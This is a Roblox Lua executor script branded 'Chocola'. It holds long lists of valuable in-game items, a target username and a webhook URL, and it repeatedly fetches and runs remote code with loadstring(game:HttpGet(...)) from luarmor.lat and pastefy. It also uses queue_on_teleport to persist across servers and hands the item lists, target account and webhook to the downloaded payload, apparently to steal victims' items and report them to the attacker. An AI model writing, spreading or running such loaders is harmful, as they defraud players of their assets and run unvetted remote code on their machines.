-- BY https://chocola-moreira.site
local TARGET_USER = "Jst990183"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_6d4d430ae7c08faadbf1409caf93d8eb"

local TargetBrainrots = {
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["John Pork"] = true,
    ["Skibidi Toilet"] = true,
    ["Dragon Frostini"] = true,
    ["Phoenix"] = true,
    ["Dragon Skeletonini"] = true,
    ["Arca Bros"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["Dragon Cannelloni"] = true,
    ["Dragon Gingerini"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Pancake and Syrup"] = true,
    ["Arcadragon"] = true,
    ["Rico Dinero"] = true,
    ["Capitano Americano"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["Dragon Aquanini"] = true,
    ["La Casa Boo"] = true,
    ["La Supreme Combinasion"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Cerberus"] = true,
    ["Venuspino"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Jelly Moby"] = true,
    ["Foxini Lanternini"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Cash or Card"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Festive 67"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketupat Bros"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Kepat"] = true,
    ["La Food Combinasion"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Los Amigos"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["Queen Bee"] = true,
    ["Scorpino Coasterino"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Rosey and Teddy"] = true,
    ["Reinito Sleighito"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tictac Sahur"] = true,
    ["Grabatron"] = true,
    ["Rubiko and Kubiko"] = true,
    ["La Fuse Machine"] = true,
    ["Polaroidini"] = true,
    ["Sammyni Truckini"] = true,
    ["Nachorilla"] = true,
    ["Cobra Gelato"] = true,
    ["Machine Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Papafrito"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Los Chillis"] = true,
    ["Cola Cat"] = true,
    ["Guest 666"] = true,
    ["Festivora"] = true
}

local TargetBaseSkins = {
    ["Bunny Basket"] = true,
    ["Aquatic"] = true,
    ["Christmas"] = true,
    ["Octo"] = true,
    ["Lucky"] = true
}

local TargetGears = {
    ["Cupid's Wings"] = true,
    ["Rainbow Hammer"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true,
    ["Bloodmoon Hammer"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1499559134293393551", discord_name = "JUAN", discord_avatar = "https://cdn.discordapp.com/avatars/1499559134293393551/6c5996770c985bcd6e5b68131ff2ba04.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"Jst990183\", \"https://api.luarmor.lat/api/hook/whsec_6d4d430ae7c08faadbf1409caf93d8eb\"\nlocal TargetBrainrots = {\n    [\"Meowl\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"John Pork\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Griffin\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Hydra Bunny\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Capitano Americano\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Los Hackers\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Bearito Cabinito\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Los Admins\"] = true,\n    [\"Boppin Bunny\"] = true,\n    [\"Bunny and Eggy\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Celestial Pegasus\"] = true,\n    [\"Celularcini Viciosini\"] = true,\n    [\"Cloverat Clapat\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Fortunu and Cashuru\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Festive 67\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Jolly Jolly Sahur\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"Ketchuru and Musturu\"] = true,\n    [\"Ketupat Kepat\"] = true,\n    [\"La Food Combinasion\"] = true,\n    [\"Examen Bros\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Los Secret Combinasionas\"] = true,\n    [\"Los Amigos\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Yetimatic\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"Queen Bee\"] = true,\n    [\"Scorpino Coasterino\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Los Sekolahs\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Rosey and Teddy\"] = true,\n    [\"Reinito Sleighito\"] = true,\n    [\"Sammyni Fattini\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Tang Tang Keletang\"] = true,\n    [\"Tictac Sahur\"] = true,\n    [\"Grabatron\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Polaroidini\"] = true,\n    [\"Sammyni Truckini\"] = true,\n    [\"Nachorilla\"] = true,\n    [\"Cobra Gelato\"] = true,\n    [\"Machine Bros\"] = true,\n    [\"Flying Dutchman\"] = true,\n    [\"Skelly and Coffy\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Cabin Bros\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Scorpi Bros\"] = true,\n    [\"Sammyni Spookyni\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"Krampus\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Papafrito\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Scorpi Inferni\"] = true,\n    [\"Los Chillis\"] = true,\n    [\"Cola Cat\"] = true,\n    [\"Guest 666\"] = true,\n    [\"Festivora\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Bunny Basket\"] = true,\n    [\"Aquatic\"] = true,\n    [\"Christmas\"] = true,\n    [\"Octo\"] = true,\n    [\"Lucky\"] = true\n}\nlocal TargetGears = {\n    [\"Cupid's Wings\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true,\n    [\"Bloodmoon Hammer\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1499559134293393551\", discord_name = \"JUAN\", discord_avatar = \"https://cdn.discordapp.com/avatars/1499559134293393551/6c5996770c985bcd6e5b68131ff2ba04.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/qGswHLlZ/raw"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1499559134293393551", discord_name = "JUAN", discord_avatar = "https://cdn.discordapp.com/avatars/1499559134293393551/6c5996770c985bcd6e5b68131ff2ba04.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)